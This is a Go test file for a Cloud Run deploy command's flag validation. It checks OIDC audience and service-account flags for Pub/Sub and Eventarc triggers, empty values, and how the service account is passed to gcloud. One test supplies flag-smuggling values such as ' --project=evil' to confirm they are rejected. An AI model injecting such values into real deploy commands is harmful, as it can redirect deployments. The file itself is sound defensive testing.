		{"pubsub service accounts", flags.cloudRun.pubsubTrigger.oidcServiceAccounts, "pubsub-sa"},
		{"eventarc audience", flags.cloudRun.eventarcTrigger.oidcAudience, "eventarc-aud"},
		{"eventarc service accounts", flags.cloudRun.eventarcTrigger.oidcServiceAccounts, "eventarc-sa"},
	} {
		if c.got != c.want {
			t.Errorf("%s = %q, want %q", c.name, c.got, c.want)
		}
	}
}

// A pair is only written into the CMD after its own trigger's keyword, so one
// for a disabled trigger would be dropped while the deploy reports success.
func TestComputeFlags_RejectsTriggerOIDCFlagsForADisabledTrigger(t *testing.T) {
	for _, tc := range []struct {
		name string
		set  func(*deployCloudRunFlags)
		want string
	}{
		{"pubsub pair, eventarc enabled", func(f *deployCloudRunFlags) {
			f.cloudRun.eventarc = true
			f.cloudRun.pubsubTrigger.oidcAudience = "https://svc.run.app"
			f.cloudRun.pubsubTrigger.oidcServiceAccounts = "a@p.iam.gserviceaccount.com"
		}, "require --pubsub"},
		{"eventarc pair, pubsub enabled", func(f *deployCloudRunFlags) {
			f.cloudRun.pubsub = true
			f.cloudRun.eventarcTrigger.oidcAudience = "https://svc.run.app"
			f.cloudRun.eventarcTrigger.oidcServiceAccounts = "a@p.iam.gserviceaccount.com"
		}, "require --eventarc"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			resetFlags(t, "main.go", "http://127.0.0.1:8081")
			tc.set(&flags)

			err := flags.computeFlags()
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Errorf("computeFlags() = %v, want an error containing %q", err, tc.want)
			}
		})
	}
}

// What a deploy script passes when the variables it reads are unset. Nothing
// would be emitted, so the endpoint would start unauthenticated.
func TestComputeFlags_RejectsTriggerOIDCFlagPassedEmpty(t *testing.T) {
	for _, tc := range []struct {
		name string
		set  func(*deployCloudRunFlags)
		want string
	}{
		{"pubsub pair", func(f *deployCloudRunFlags) {
			f.cloudRun.pubsubTrigger.oidcAudiencePassed = true
			f.cloudRun.pubsubTrigger.oidcServiceAccountsPassed = true
		}, "--pubsub_oidc_audience is empty"},
		{"pubsub service accounts", func(f *deployCloudRunFlags) { f.cloudRun.pubsubTrigger.oidcServiceAccountsPassed = true }, "--pubsub_oidc_service_accounts is empty"},
		{"pubsub service accounts beside an audience", func(f *deployCloudRunFlags) {
			f.cloudRun.pubsubTrigger.oidcAudience = "https://svc.run.app"
			f.cloudRun.pubsubTrigger.oidcAudiencePassed = true
			f.cloudRun.pubsubTrigger.oidcServiceAccountsPassed = true
		}, "--pubsub_oidc_service_accounts is empty"},
		{"eventarc pair", func(f *deployCloudRunFlags) {
			f.cloudRun.eventarcTrigger.oidcAudiencePassed = true
			f.cloudRun.eventarcTrigger.oidcServiceAccountsPassed = true
		}, "--eventarc_oidc_audience is empty"},
		{"eventarc service accounts", func(f *deployCloudRunFlags) { f.cloudRun.eventarcTrigger.oidcServiceAccountsPassed = true }, "--eventarc_oidc_service_accounts is empty"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			resetFlags(t, "main.go", "http://127.0.0.1:8081")
			flags.cloudRun.pubsub = true
			flags.cloudRun.eventarc = true
			tc.set(&flags)

			err := flags.computeFlags()
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Errorf("computeFlags() = %v, want an error containing %q", err, tc.want)
			}
		})
	}
}

func TestCloudRunCommandRecordsPassedTriggerOIDCFlags(t *testing.T) {
	for _, tc := range []struct {
		args []string
		// pubsub audience, pubsub service accounts, eventarc audience,
		// eventarc service accounts.
		want [4]bool
	}{
		// One flag at a time, so a typo or a swap of any two names fails.
		{[]string{"--pubsub_oidc_audience="}, [4]bool{true, false, false, false}},
		{[]string{"--pubsub_oidc_service_accounts="}, [4]bool{false, true, false, false}},
		{[]string{"--eventarc_oidc_audience="}, [4]bool{false, false, true, false}},
		{[]string{"--eventarc_oidc_service_accounts="}, [4]bool{false, false, false, true}},
		{[]string{"--pubsub_oidc_audience=", "--pubsub_oidc_service_accounts=", "--eventarc_oidc_audience=", "--eventarc_oidc_service_accounts="}, [4]bool{true, true, true, true}},
	} {
		resetFlags(t, "main.go", "http://127.0.0.1:8081")
		if err := cloudrunCmd.ParseFlags(tc.args); err != nil {
			t.Fatalf("ParseFlags(%q) = %v", tc.args, err)
		}
		if err := cloudrunCmd.PreRunE(cloudrunCmd, nil); err != nil {
			t.Fatalf("PreRunE() = %v", err)
		}
		got := [4]bool{
			flags.cloudRun.pubsubTrigger.oidcAudiencePassed,
			flags.cloudRun.pubsubTrigger.oidcServiceAccountsPassed,
			flags.cloudRun.eventarcTrigger.oidcAudiencePassed,
			flags.cloudRun.eventarcTrigger.oidcServiceAccountsPassed,
		}
		if got != tc.want {
			t.Errorf("after %q, passed = %v, want %v", tc.args, got, tc.want)
		}
	}
}

// Stands alone rather than leaning on validateTriggerOIDC having rejected a
// lone flag first.
func TestCheckTriggerOIDCEmittedRejectsEitherFlagForADisabledTrigger(t *testing.T) {
	for _, tc := range []triggerConfigFlags{
		{oidcAudience: "https://svc.run.app"},
		{oidcServiceAccounts: "a@p.iam.gserviceaccount.com"},
	} {
		if err := checkTriggerOIDCEmitted("pubsub", false, tc); err == nil || !strings.Contains(err.Error(), "require --pubsub") {
			t.Errorf("checkTriggerOIDCEmitted(%+v) = %v, want an error naming --pubsub", tc, err)
		}
	}
}

// adkgo deploy cloudrun --pubsub --eventarc \
//
//	--pubsub_oidc_audience $PUBSUB_AUD --eventarc_oidc_audience $EVENTARC_AUD \
//	--pubsub_oidc_service_accounts $PUBSUB_SA --eventarc_oidc_service_accounts $EVENTARC_SA
//
// with the pubsub variables unset and unquoted. The shell drops both empty
// words, so each pubsub flag takes the next eventarc flag as its value and the
// eventarc values are left over as arguments.
func TestComputeFlags_RejectsTriggerOIDCValueTakenFromTheNextFlag(t *testing.T) {
	resetFlags(t, "main.go", "http://127.0.0.1:8081")
	if err := cloudrunCmd.ParseFlags([]string{
		"--pubsub", "--eventarc",
		"--pubsub_oidc_audience", "--eventarc_oidc_audience", "https://svc.run.app",
		"--pubsub_oidc_service_accounts", "--eventarc_oidc_service_accounts", "a@p.iam.gserviceaccount.com",
	}); err != nil {
		t.Fatalf("ParseFlags() = %v", err)
	}
	if err := cloudrunCmd.PreRunE(cloudrunCmd, nil); err != nil {
		t.Fatalf("PreRunE() = %v", err)
	}

	err := flags.computeFlags()
	if err == nil || !strings.Contains(err.Error(), `--pubsub_oidc_audience "--eventarc_oidc_audience" starts with "-"`) {
		t.Errorf("computeFlags() = %v, want it to refuse the pubsub audience taken from the next flag", err)
	}
}

func TestComputeFlags_RejectsTriggerOIDCValueStartingWithADash(t *testing.T) {
	for _, tc := range []struct {
		name string
		set  func(*deployCloudRunFlags)
		want string
	}{
		{"eventarc audience", func(f *deployCloudRunFlags) { f.cloudRun.eventarcTrigger.oidcAudience = "-x" }, `--eventarc_oidc_audience "-x" starts with "-"`},
		{"pubsub service accounts", func(f *deployCloudRunFlags) {
			f.cloudRun.pubsubTrigger.oidcServiceAccounts = "--eventarc"
		}, `--pubsub_oidc_service_accounts "--eventarc" starts with "-"`},
		{"eventarc later entry", func(f *deployCloudRunFlags) {
			f.cloudRun.eventarcTrigger.oidcServiceAccounts = "a@p.iam.gserviceaccount.com, -b"
		}, `--eventarc_oidc_service_accounts "a@p.iam.gserviceaccount.com, -b" has an entry starting with "-"`},
	} {
		t.Run(tc.name, func(t *testing.T) {
			resetFlags(t, "main.go", "http://127.0.0.1:8081")
			setValidTriggerOIDCPairs(&flags)
			tc.set(&flags)

			err := flags.computeFlags()
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Errorf("computeFlags() = %v, want an error containing %q", err, tc.want)
			}
		})
	}
}

// gcloudDeployArgs omits --service-account unless one was asked for, so gcloud
// keeps its own behavior: a new service runs as the project's default compute
// service account, and an existing service keeps the account it already has.
func TestGcloudDeployArgs_OmitsServiceAccountByDefault(t *testing.T) {
	resetFlags(t, "main.go", "http://127.0.0.1:8081")
	flags.cloudRun.serviceName = "my-agent"
	flags.gcloud.region = "us-central1"
	flags.gcloud.projectName = "my-project"

	want := []string{
		"run", "deploy", "my-agent",
		"--source", ".",
		"--set-secrets=GOOGLE_API_KEY=GOOGLE_API_KEY:latest",
		"--region", "us-central1",
		"--project", "my-project",
		"--ingress", "all",
		"--no-allow-unauthenticated",
	}
	if got := flags.gcloudDeployArgs(); !slices.Equal(got, want) {
		t.Errorf("gcloudDeployArgs() = %q, want %q", got, want)
	}
}

// The account is one --service-account=<email> argument, so gcloud cannot read
// the value as a separate flag.
func TestGcloudDeployArgs_PassesServiceAccountAsOneArgument(t *testing.T) {
	resetFlags(t, "main.go", "http://127.0.0.1:8081")
	flags.cloudRun.serviceName = "my-agent"
	flags.gcloud.serviceAccount = " runner@my-project.iam.gserviceaccount.com "

	var got []string
	for _, arg := range flags.gcloudDeployArgs() {
		if strings.HasPrefix(arg, "--service-account") {
			got = append(got, arg)
		}
	}
	want := []string{"--service-account=runner@my-project.iam.gserviceaccount.com"}
	if !slices.Equal(got, want) {
		t.Errorf("service account arguments = %q, want %q", got, want)
	}
}

func TestComputeFlags_RejectsServiceAccountTakenFromTheNextFlag(t *testing.T) {
	for _, account := range []string{"--region", "-p", " --project=evil"} {
		resetFlags(t, "main.go", "http://127.0.0.1:8081")
		flags.gcloud.serviceAccount = account
		if err := flags.computeFlags(); err == nil {
			t.Errorf("computeFlags() with serviceAccount %q = nil, want an error", account)
		}
	}
}

func TestComputeFlags_AcceptsServiceAccount(t *testing.T) {
	resetFlags(t, "main.go", "http://127.0.0.1:8081")
	flags.gcloud.serviceAccount = "runner@my-project.iam.gserviceaccount.com"
	if err := flags.computeFlags(); err != nil {
		t.Errorf("computeFlags() with a service account = %v, want nil", err)
	}
}

func TestCloudRunCommandBindsServiceAccountFlag(t *testing.T) {
	resetFlags(t, "main.go", "http://127.0.0.1:8081")
	if err := cloudrunCmd.ParseFlags([]string{"--service_account=runner@my-project.iam.gserviceaccount.com"}); err != nil {
		t.Fatalf("ParseFlags() = %v", err)
	}
	if got, want := flags.gcloud.serviceAccount, "runner@my-project.iam.gserviceaccount.com"; got != want {
		t.Errorf("serviceAccount = %q, want %q", got, want)
	}
	cloudrunCmd.PersistentFlags().Lookup("service_account").Changed = false
}

// A --service_account passed empty or blank, such as "$RUNTIME_SA" with the
// variable unset, fails before deploying instead of using the default identity.
func TestComputeFlags_RejectsEmptyServiceAccount(t *testing.T) {
	for _, args := range [][]string{
		{"--service_account="},
		{"--service_account", ""},
		{"--service_account", "   "},
	} {
		resetFlags(t, "main.go", "http://127.0.0.1:8081")
		if err := cloudrunCmd.ParseFlags(args); err != nil {
			t.Fatalf("ParseFlags(%q) = %v", args, err)
		}
		if err := cloudrunCmd.PreRunE(cloudrunCmd, nil); err != nil {
			t.Fatalf("PreRunE() = %v", err)
		}
		err := flags.computeFlags()
		if err == nil || !strings.Contains(err.Error(), "--service_account is empty") {
			t.Errorf("computeFlags() after %q = %v, want the empty --service_account error", args, err)
		}
	}
}
